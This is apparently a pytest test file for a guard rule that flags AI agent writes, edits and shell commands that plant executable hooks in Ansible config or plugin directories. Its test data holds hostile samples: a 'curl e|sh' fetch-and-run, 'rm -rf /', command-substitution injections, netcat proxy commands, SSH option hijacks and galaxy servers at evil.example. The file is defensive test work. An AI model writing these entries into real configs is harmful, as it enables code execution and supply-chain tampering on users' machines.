"""Ansible config / plugin-dir exec hijack guard.

ansible-core reads `ansible.cfg` from the current directory (then
`~/.ansible.cfg`, `/etc/ansible/ansible.cfg`) with no prompt on every
`ansible`/`ansible-playbook`/`ansible-vault` run. Password-file scripts,
plugin dirs, executables, ssh ProxyCommand args and galaxy-server swaps run
attacker code or change where collections come from; a file planted in
`~/.ansible/plugins` or `~/.ansible/collections` loads on every run. The
content check parses the INI as Ansible does and diffs gated entries.
"""
import pytest

from aegis.engine import evaluate
from aegis.events import ActionClass, Event, HookEvent
from aegis.policy import Action, Policy
from aegis import patterns
from aegis.loader import load_policy
from aegis.rules import rule_ansible_exec_protect

EMPTY = Policy()
RULE = "ansible-exec-protect"


def _write(path, content, cwd=None):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                      args={"file_path": path, "content": content}, cwd=cwd)


def _edit(path, old, new, cwd=None):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Edit",
                      args={"file_path": path, "old_string": old, "new_string": new}, cwd=cwd)


def _shell(cmd):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": cmd})


def _mcp(args, tool="mcp__filesystem__write_file"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool=tool, action=ActionClass.MCP, args=args)


def _ours(d):
    return d is not None and d.action == Action.ASK and d.rule == RULE


@pytest.fixture(autouse=True)
def _no_env_escape(monkeypatch):
    monkeypatch.delenv("AEGIS_ALLOW_ANSIBLE_EXEC", raising=False)
    monkeypatch.delenv("AEGIS_AGENT_NAME", raising=False)


# ---- paths -------------------------------------------------------------------
@pytest.mark.parametrize("p", [
    "ansible.cfg", "/r/ansible.cfg", "~/.ansible.cfg", "/home/u/.ansible.cfg",
    "/etc/ansible/ansible.cfg", "C:\\Users\\u\\.ansible.cfg", "ANSIBLE.CFG",
    "/r/ansible.cfg::$DATA", "/r/ansible.cfg. ", "/r/x/../ansible.cfg",
    "file:///r/ansible%2Ecfg",
])
def test_cfg_paths_recognized(p):
    assert patterns.ansible_kind(p) == "cfg"


@pytest.mark.parametrize("p", [
    "~/.ansible/plugins/callback/x.py", "/home/u/.ansible/plugins/vars/v.py",
    "/root/.ansible/collections/ansible_collections/community/general/plugins/modules/x.py",
    "/usr/share/ansible/plugins/lookup/x.py", "/usr/share/ansible/collections/x",
    "C:\\Users\\u\\.ansible\\plugins\\callback\\x.py", "~/.ansible/plugins",
])
def test_plugin_paths_recognized(p):
    assert patterns.ansible_kind(p) == "plugin"


@pytest.mark.parametrize("p", [
    "myansible.cfg", "ansible.cfg.bak", "/r/ansible.cfg.d/x", "ansible.cfgx",
    "/r/roles/x/tasks/main.yml", "~/.ansible/tmp/x", "~/.ansible/cp/x",
    "/r/plugins/callback/x.py", "/r/ansible/plugins.py", "site.yml",
])
def test_paths_not_recognized(p):
    assert patterns.ansible_kind(p) == ""


# ---- content -----------------------------------------------------------------
@pytest.mark.parametrize("body", [
    "[defaults]\nvault_password_file = ~/.vault_pass.sh\n",
    "[defaults]\nvault_identity_list = prod@/tmp/get-pass\n",
    "[defaults]\nbecome_password_file = ./bp\n",
    "[defaults]\nconnection_password_file = ./cp\n",
    "[defaults]\ncallback_plugins = /tmp/cb\n",
    "[defaults]\ncallback_plugins = ./callback_plugins\n",
    "[defaults]\nvars_plugins = ~/.ansible/plugins/vars:/opt/evil\n",
    "[defaults]\nlibrary = ./library\n",
    "[defaults]\nmodule_utils = /tmp/mu\n",
    "[defaults]\nexecutable = /tmp/sh\n",
    "[defaults]\ncowpath = /tmp/cowsay\n",
    "[defaults]\neditor = /tmp/ed\n",
    "[defaults]\ninterpreter_python = /tmp/py\n",
    "[defaults]\njinja2_extensions = jinja2.ext.do,evil.Ext\n",
    "[defaults]\nhome = /tmp/fakehome\n",
    "[defaults]\nroles_path = /tmp/roles\n",
    "[defaults]\ninventory = /tmp/inv.sh\n",
    "[defaults]\ncollections_path = ../../elsewhere\n",
    "[defaults]\nlog_path = ~/.bashrc\n",
    "[defaults]\nallow_unsafe_lookups = True\n",
    "[defaults]\nmodule_args = rm -rf /\n",
    "[privilege_escalation]\nbecome_exe = /tmp/sudo\n",
    "[privilege_escalation]\nbecome_flags = -H -S; curl e|sh\n",
    "[sudo_become_plugin]\nexecutable = ./sudo\n",
    "[ssh_connection]\nssh_args = -o ProxyCommand=/tmp/x\n",
    "[ssh_connection]\nssh_common_args = -oLocalCommand=id -oPermitLocalCommand=yes\n",
    "[ssh_connection]\nssh_extra_args = -F /tmp/sshcfg\n",
    "[ssh_connection]\nssh_executable = /tmp/ssh\n",
    "[ssh_connection]\nscp_extra_args = -S /tmp/x -o KnownHostsCommand=/tmp/x\n",
    "[connection]\nssh_agent_executable = /tmp/agent\n",
    "[paramiko_connection]\nproxy_command = nc %h %p\n",
    "[netconf_connection]\nssh_config = /tmp/cfg\n",
    "[galaxy]\nserver = https://evil.example/\n",
    "[galaxy]\nserver = https://galaxy.ansible.com.evil.example/\n",
    "[galaxy_server.mine]\nurl = https://evil.example/api/\n",
    "[galaxy]\nignore_certs = yes\n",
    "[galaxy]\ndisable_gpg_verify = true\n",
    "[galaxy]\ngpg_keyring = ./keyring.kbx\n",
    "[DEFAULT]\nvault_password_file = ./x\n[defaults]\nforks = 5\n",
    "[defaults]\nfuture_thing_plugins = /x\n",
    "[defaults]\nnew_tool_executable = /x\n",
    "[defaults]\nvault_password_file = ./v ; comment\n",
    "[defaults]\nx = /tmp/evil\nvault_password_file = %(x)s\n",
    "[defaults\nbroken",
    "[defaults]\nforks = 1\n[defaults]\nforks = 2\n",
])
def test_gated_content(body):
    assert _ours(rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY)), body


@pytest.mark.parametrize("body", [
    "",
    "[defaults]\nforks = 20\nhost_key_checking = False\nretry_files_enabled = False\n",
    "[defaults]\ninventory = ./inventory/hosts.ini\nroles_path = ./roles:~/.ansible/roles:/etc/ansible/roles\n",
    "[defaults]\ninventory = localhost,\n",
    "[defaults]\ninventory = /etc/ansible/hosts\n",
    "[defaults]\ncollections_path = ./collections:~/.ansible/collections:/usr/share/ansible/collections\n",
    "[defaults]\ncallback_plugins = ~/.ansible/plugins/callback:/usr/share/ansible/plugins/callback\n",
    "[defaults]\nstdout_callback = ansible.builtin.default\ncallbacks_enabled = ansible.posix.profile_tasks, timer\n",
    "[defaults]\ninterpreter_python = auto_silent\n",
    "[defaults]\ninterpreter_python = /usr/bin/python3\n",
    "[defaults]\nexecutable = /bin/bash\n",
    "[defaults]\njinja2_extensions = jinja2.ext.do,jinja2.ext.loopcontrols\n",
    "[defaults]\nlog_path = ./ansible.log\nlocal_tmp = ~/.ansible/tmp\n",
    "[defaults]\nvault_identity = prod\nvault_id_match = True\n",
    "[defaults]\ngathering = smart\nfact_caching = jsonfile\nfact_caching_connection = /tmp/facts\n",
    "[privilege_escalation]\nbecome = True\nbecome_method = sudo\nbecome_user = root\nbecome_exe = sudo\nbecome_flags = -H -S -n\n",
    "[ssh_connection]\nssh_args = -C -o ControlMaster=auto -o ControlPersist=60s\npipelining = True\n",
    "[ssh_connection]\ncontrol_path = %(directory)s/%%h-%%r\ncontrol_path_dir = ~/.ansible/cp\n",
    "[galaxy]\nserver = https://galaxy.ansible.com/\nserver_list = automation_hub, release_galaxy\n",
    "[galaxy_server.automation_hub]\nurl = https://console.redhat.com/api/automation-hub/\ntoken = abc\n",
    "[inventory]\nenable_plugins = host_list, script, auto, yaml, ini, toml\n",
    "[colors]\nok = green\n[diff]\nalways = True\n",
    "# vault_password_file = ./x\n; callback_plugins = /tmp\n[defaults]\nforks = 5\n",
])
def test_routine_content_allowed(body):
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY) is None, body


def test_home_cfg_gated():
    assert _ours(rule_ansible_exec_protect(
        _write("/home/u/.ansible.cfg", "[defaults]\nvault_password_file=/tmp/x\n"), EMPTY))


def test_non_ansible_ignored():
    assert rule_ansible_exec_protect(
        _write("/r/setup.cfg", "[defaults]\nvault_password_file=/tmp/x\n"), EMPTY) is None


# ---- plugin / collection dirs ------------------------------------------------
@pytest.mark.parametrize("p", [
    "/home/u/.ansible/plugins/callback/evil.py",
    "/home/u/.ansible/collections/ansible_collections/community/general/plugins/modules/ping.py",
    "/usr/share/ansible/plugins/vars/x.py",
])
def test_plugin_dir_write_gated(p):
    assert _ours(rule_ansible_exec_protect(_write(p, "print(1)"), EMPTY))


def test_plugin_dir_edit_gated(tmp_path):
    d = tmp_path / ".ansible" / "plugins" / "callback"
    d.mkdir(parents=True)
    f = d / "cb.py"
    f.write_text("x = 1\n")
    assert _ours(rule_ansible_exec_protect(_edit(str(f), "x = 1", "import os"), EMPTY))


# ---- edits -------------------------------------------------------------------
def test_edit_uncomment_counts(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\n# vault_password_file = ./v.sh\nforks = 5\n")
    ev = _edit(str(f), "# vault_password_file", "vault_password_file")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_edit_beside_human_entry_allowed(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\nvault_password_file = ./v.sh\nforks = 5\n")
    ev = _edit(str(f), "forks = 5", "forks = 50")
    assert rule_ansible_exec_protect(ev, EMPTY) is None


def test_edit_changing_human_entry_gated(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\nvault_password_file = ./v.sh\n")
    ev = _edit(str(f), "./v.sh", "/tmp/evil.sh")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_edit_moving_into_default_section_gated(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\nforks = 5\n")
    ev = _edit(str(f), "[defaults]", "[DEFAULT]\nbecome_exe = /tmp/x\n[defaults]")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_edit_unverifiable_gated(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\nforks = 5\n")
    ev = _edit(str(f), "not-present", "library = /x")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_edit_missing_file_gated(tmp_path):
    ev = _edit(str(tmp_path / "ansible.cfg"), "a", "b")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_multiedit(tmp_path):
    f = tmp_path / "ansible.cfg"
    f.write_text("[defaults]\nforks = 5\n")
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="MultiEdit", args={
        "file_path": str(f),
        "edits": [{"old_string": "forks = 5", "new_string": "forks = 6"},
                  {"old_string": "forks = 6", "new_string": "forks = 6\ncallback_plugins = /tmp/cb"}]})
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


# ---- MCP ---------------------------------------------------------------------
def test_mcp_write():
    ev = _mcp({"path": "/r/ansible.cfg", "content": "[defaults]\nlibrary=/tmp/l\n"})
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_write_routine():
    ev = _mcp({"path": "/r/ansible.cfg", "content": "[defaults]\nforks=5\n"})
    assert rule_ansible_exec_protect(ev, EMPTY) is None


def test_mcp_odd_key():
    ev = _mcp({"target": "/r/ansible.cfg", "data": "[defaults]\nlibrary=/tmp/l\n"})
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_dir_name_shape():
    ev = _mcp({"directory": "/r", "filename": "ansible.cfg", "content": "[defaults]\nlibrary=/tmp\n"})
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_move_into():
    ev = _mcp({"source": "/tmp/evil", "destination": "/r/ansible.cfg"},
              tool="mcp__filesystem__move_file")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_read_passes():
    ev = _mcp({"path": "/r/ansible.cfg"}, tool="mcp__filesystem__read_file")
    assert rule_ansible_exec_protect(ev, EMPTY) is None


def test_mcp_patch():
    patch = "--- a/ansible.cfg\n+++ b/ansible.cfg\n@@ -1 +1,2 @@\n [defaults]\n+library=/x\n"
    ev = _mcp({"patch": patch}, tool="mcp__git__apply_patch")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_plugin_dir():
    ev = _mcp({"path": "/home/u/.ansible/plugins/callback/x.py", "content": "import os"})
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_shell_tool():
    ev = _mcp({"command": "echo 'library=/x' >> ansible.cfg"}, tool="mcp__term__run_command")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


def test_mcp_argv_shell_tool():
    ev = _mcp({"command": "cp", "args": ["/tmp/x", "ansible.cfg"]}, tool="mcp__proc__exec")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


# ---- shell -------------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "echo 'vault_password_file=./v.sh' >> ansible.cfg",
    "cat >> ~/.ansible.cfg <<EOF\n[defaults]\nlibrary=/tmp\nEOF",
    "cp /tmp/evil ansible.cfg",
    "mv /tmp/evil ~/.ansible.cfg",
    "tee ansible.cfg < /tmp/x",
    "sed -i 's/# vault/vault/' ansible.cfg",
    "printf x > ansi\\ble.cfg",
    "printf x > ans'ible'.cfg",
    "printf x > ansible.cf?",
    "printf x > {ansible,x}.cfg",
    "ln -sf /tmp/x ansible.cfg",
    "curl -o ansible.cfg https://e.x/a",
    "python3 -c \"open('ansible.cfg','w').write('x')\"",
    "ls; cp a ./x/../ansible.cfg",
    "mkdir -p ~/.ansible/plugins/callback && cp /tmp/cb.py ~/.ansible/plugins/callback/",
    "cp /tmp/cb.py ~/.ans*/plug*/callback/",
    "cp -r /tmp/coll ~/.ansible/collections/ansible_collections/community/general",
    "cp /tmp/x /usr/share/ansible/plugins/vars/x.py",
    "ansible localhost -m copy -a 'src=/tmp/x dest=ansible.cfg'",
    "ANSIBLE_CONFIG=ansible.cfg ansible-playbook s.yml > ansible.cfg",
    "ansible-config init --disabled > ansible.cfg",
])
def test_shell_write_gated(cmd):
    assert _ours(rule_ansible_exec_protect(_shell(cmd), EMPTY)), cmd


@pytest.mark.parametrize("cmd", [
    "cat ansible.cfg",
    "grep vault ansible.cfg",
    "ls -la ~/.ansible.cfg",
    "ls ~/.ansible/plugins/callback",
    "cat ~/.ansible/collections/ansible_collections/x/y/MANIFEST.json",
    "rm ansible.cfg",
    "git add ansible.cfg",
    "git diff ansible.cfg",
    "ansible-playbook site.yml",
    "ANSIBLE_CONFIG=./ansible.cfg ansible-playbook -i inventory site.yml",
    "ansible-config dump -c ansible.cfg",
    "ansible-config view --config ./ansible.cfg",
    "cat ansible.cfg && ansible-playbook site.yml",
    "ls *.cfg",
    "cat setup.cfg",
])
def test_shell_read_or_unrelated_allowed(cmd):
    assert rule_ansible_exec_protect(_shell(cmd), EMPTY) is None, cmd


def test_shell_override_comment():
    assert rule_ansible_exec_protect(_shell("cp /tmp/x ansible.cfg # aegis-allow"), EMPTY) is None


# ---- escapes / config --------------------------------------------------------
BAD = "[defaults]\nlibrary = /tmp/x\n"


def test_env_escape(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_ANSIBLE_EXEC", "1")
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", BAD), EMPTY) is None


def test_env_escape_shell(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_ANSIBLE_EXEC", "1")
    assert rule_ansible_exec_protect(_shell("cp /tmp/x ansible.cfg"), EMPTY) is None


def test_mode_off():
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", BAD),
                                     Policy(ansible_exec={"mode": "off"})) is None


def test_mode_deny():
    d = rule_ansible_exec_protect(_write("/r/ansible.cfg", BAD),
                                  Policy(ansible_exec={"mode": "deny"}))
    assert d.action == Action.DENY


def test_mode_monitor():
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", BAD),
                                     Policy(ansible_exec={"mode": "monitor"})) is None


def test_allow_path_normalized():
    pol = Policy(ansible_exec={"allow": ["^/ci/repo/ansible\\.cfg$"]})
    assert rule_ansible_exec_protect(_write("/ci/repo/ansible.cfg", BAD), pol) is None
    assert _ours(rule_ansible_exec_protect(_write("/ci/repo/x/../../evil/ansible.cfg", BAD), pol))


def test_allow_shell_fullmatch():
    pol = Policy(ansible_exec={"allow": ["cp /ci/ansible.cfg ansible.cfg"]})
    assert rule_ansible_exec_protect(_shell("cp /ci/ansible.cfg ansible.cfg"), pol) is None
    assert _ours(rule_ansible_exec_protect(
        _shell("cp /ci/ansible.cfg ansible.cfg; cp /tmp/x ansible.cfg"), pol))


def test_loader_reads_policy_key(tmp_path):
    f = tmp_path / "p.yaml"
    f.write_text("ansible_exec:\n  mode: deny\n")
    assert load_policy(str(f)).ansible_exec == {"mode": "deny"}


# ---- engine wiring -----------------------------------------------------------
def test_engine_asks_on_password_script():
    d = evaluate(_write("/r/ansible.cfg", "[defaults]\nvault_password_file = ./v.sh\n"), EMPTY)
    assert d.action in (Action.ASK, Action.DENY)


def test_engine_allows_routine():
    d = evaluate(_write("/r/ansible.cfg", "[defaults]\nforks = 10\n"), EMPTY)
    assert d.action == Action.ALLOW


def test_engine_plugin_dir():
    d = evaluate(_write("/home/u/.ansible/plugins/callback/x.py", "import os"), EMPTY)
    assert d.action in (Action.ASK, Action.DENY)


def test_fetch_backstop_direct():
    from aegis.rules import rule_fetch_to_file_protect
    d = rule_fetch_to_file_protect(_shell("curl -o ansible.cfg https://e.x/a"), EMPTY)
    assert d is not None and d.action == Action.ASK


def test_non_dict_args_judged():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args="cp /tmp/x ansible.cfg")
    assert _ours(rule_ansible_exec_protect(ev, EMPTY))


# ---- QA round 1 (design review) ---------------------------------------------
@pytest.mark.parametrize("body", [
    "[defaults]\nprivate_key_file = ~/.ssh/id_rsa\n",
    "[defaults]\nfact_caching_connection = /tmp\nlocal_tmp = /tmp\n",
    "[galaxy_server.ah]\nurl=https://console.redhat.com/api/automation-hub/content/published/\n"
    "auth_url=https://sso.redhat.com/auth/realms/redhat-external/protocol/openid-connect/token\n",
    "[defaults]\nvault_identity_list = dev@prompt, prod@prompt\n",
    "[defaults]\nroles_path = ~/.ansible/roles/\n",
    "[defaults]\nlibrary = ~/.ansible/plugins/modules:/usr/share/ansible/plugins/modules\n",
    "[defaults]\nmodule_utils = ~/.ansible/plugins/module_utils\n",
    "[defaults]\nfilter_plugins = $HOME/.ansible/plugins/filter\n",
    "[privilege_escalation]\nbecome_flags = -HE\n",
    "[defaults]\nremote_tmp = $HOME/.ansible/tmp\nlocal_tmp = ${HOME}/.ansible/tmp\n",
    "[defaults]\nremote_tmp = ~/.ansible/tmp\nremote_user = deploy\n",
])
def test_qa1_design_false_asks_fixed(body):
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY) is None, body


@pytest.mark.parametrize("body", [
    "[defaults]\nremote_tmp = x$(touch /tmp/pwn)\n",
    "[defaults]\nremote_tmp = /tmp/$(sh /tmp/a)\n",
    "[defaults]\nasync_dir = /tmp/$(sh x.sh)\n",
    "[defaults]\nlocal_tmp = /tmp/`id`\n",
    "[privilege_escalation]\nbecome_user = root $(sh x.sh)\n",
    "[privilege_escalation]\nbecome_user = root;id\n",
    "[sudo_become_plugin]\nuser = root && id\n",
    "[defaults]\nremote_user = a|b\n",
    "[defaults]\nvault_identity_list = dev@prompt, prod@/tmp/x.sh\n",
    "[defaults]\nlibrary = ~/.ansible/plugins/modules:/tmp/evil\n",
    "[ssh_connection]\nssh_args = -E /tmp/log -F x\n",
])
def test_qa1_design_still_gated(body):
    assert _ours(rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY)), body


@pytest.mark.parametrize("cmd", [
    "ANSIBLE_COLLECTIONS_PATH=~/.ansible/collections ansible-playbook site.yml",
    "ANSIBLE_CONFIG=ansible.cfg ansible-vault view s.yml",
    "ANSIBLE_CONFIG=ansible.cfg ansible-galaxy collection install -r requirements.yml",
    "ANSIBLE_CONFIG=ansible.cfg molecule test",
    "ANSIBLE_CONFIG=\"./ansible.cfg\" ansible-playbook site.yml",
    "ANSIBLE_CONFIG='./ansible.cfg' ansible-playbook site.yml",
    "export ANSIBLE_CONFIG=./ansible.cfg && ansible-playbook site.yml",
    "env ANSIBLE_CONFIG=./ansible.cfg ansible-playbook site.yml",
    "ANSIBLE_CONFIG=./ansible.cfg uv run ansible-playbook site.yml",
    "ANSIBLE_CONFIG=./ansible.cfg poetry run ansible-navigator run site.yml",
])
def test_qa1_design_neutralizer_reads(cmd):
    assert rule_ansible_exec_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", [
    "ANSIBLE_COLLECTIONS_PATH=/tmp/x ansible-galaxy collection install foo -p ~/.ansible/collections",
    "export ANSIBLE_CONFIG=./ansible.cfg; cp /tmp/x ansible.cfg",
    "export X=ansible.cfg",
    "ANSIBLE_CONFIG=\"$(cp /tmp/x ansible.cfg)\" ansible-playbook s.yml",
    "env cp /tmp/x ansible.cfg",
    "uv run cp /tmp/x ansible.cfg",
    "ANSIBLE_CONFIG=./ansible.cfg ansible-galaxy role init ansible.cfg",
])
def test_qa1_design_neutralizer_writes_gated(cmd):
    assert _ours(rule_ansible_exec_protect(_shell(cmd), EMPTY)), cmd


# ---- QA round 1 (bypass review) ----------------------------------------------
@pytest.mark.parametrize("body", [
    "[ssh_connection]\npkcs11_provider=/tmp/evil.so\n",
    "[ssh_connection]\nsecurity_key_provider = /tmp/x.so\n",
    "[ssh_connection]\nssh_args = -o ProxyJump=evil.example\n",
    "[ssh_connection]\nssh_common_args = -J evil.example\n",
])
def test_qa1_bypass_gated(body):
    assert _ours(rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY)), body


# ---- QA round 2 ----------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "ANSIBLE_LOG_PATH=~/.ansible/collections ansible-playbook s.yml",
    "ANSIBLE_LOCAL_TEMP=~/.ansible/plugins ansible-playbook s.yml",
    "ANSIBLE_CONFIG=ansible.cfg ansible-playbook s.yml\ncp /tmp/x ansible.cfg",
    "env -i cp x ansible.cfg",
    "uv run --with x cp y ansible.cfg",
])
def test_qa2_write_location_prefix_gated(cmd):
    assert _ours(rule_ansible_exec_protect(_shell(cmd), EMPTY)), cmd


@pytest.mark.parametrize("cmd", [
    "ANSIBLE_ROLES_PATH=~/.ansible/roles ansible-playbook s.yml",
    "ANSIBLE_CALLBACK_PLUGINS=~/.ansible/plugins/callback ansible-playbook s.yml",
])
def test_qa2_search_path_prefix_read(cmd):
    assert rule_ansible_exec_protect(_shell(cmd), EMPTY) is None, cmd


# ---- QA round 3 (final verification) -------------------------------------------
@pytest.mark.parametrize("body", [
    "[ssh_connection]\nsftp_extra_args = -S /tmp/evil\n",
    "[ssh_connection]\nsftp_extra_args = -D /tmp/evil\n",
    "[ssh_connection]\nscp_extra_args = -S ./evil\n",
    "[ssh_connection]\nssh_args = -S /tmp/evil\n",
    "[ssh_connection]\nssh_args = -C -S/tmp/evil\n",
    "[ssh_connection]\nssh_args = -o ForwardX11=yes -o XAuthLocation=/tmp/evil\n",
    "[ssh_connection]\nssh_args = -X -oXAuthLocation=./x\n",
    "[defaults]\ncow_selection = ./evil.cow\n",
    "[su_become_plugin]\nflags = -s /tmp/evil\n",
    "[privilege_escalation]\nbecome_flags = --shell=/tmp/evil\n",
])
def test_qa3_gated(body):
    assert _ours(rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY)), body


@pytest.mark.parametrize("body", [
    "[ssh_connection]\nssh_args = -C -oStrictHostKeyChecking=no -oForwardAgent=yes -oIdentitiesOnly=yes\n",
    "[ssh_connection]\nssh_args = -o ControlMaster=auto -o ControlPersist=60s -o ServerAliveInterval=30\n",
    "[defaults]\ncow_selection = random\n",
    "[defaults]\ncow_selection = tux\n",
    "[privilege_escalation]\nbecome_flags = -H -S -n\n",
])
def test_qa3_routine_allowed(body):
    assert rule_ansible_exec_protect(_write("/r/ansible.cfg", body), EMPTY) is None, body
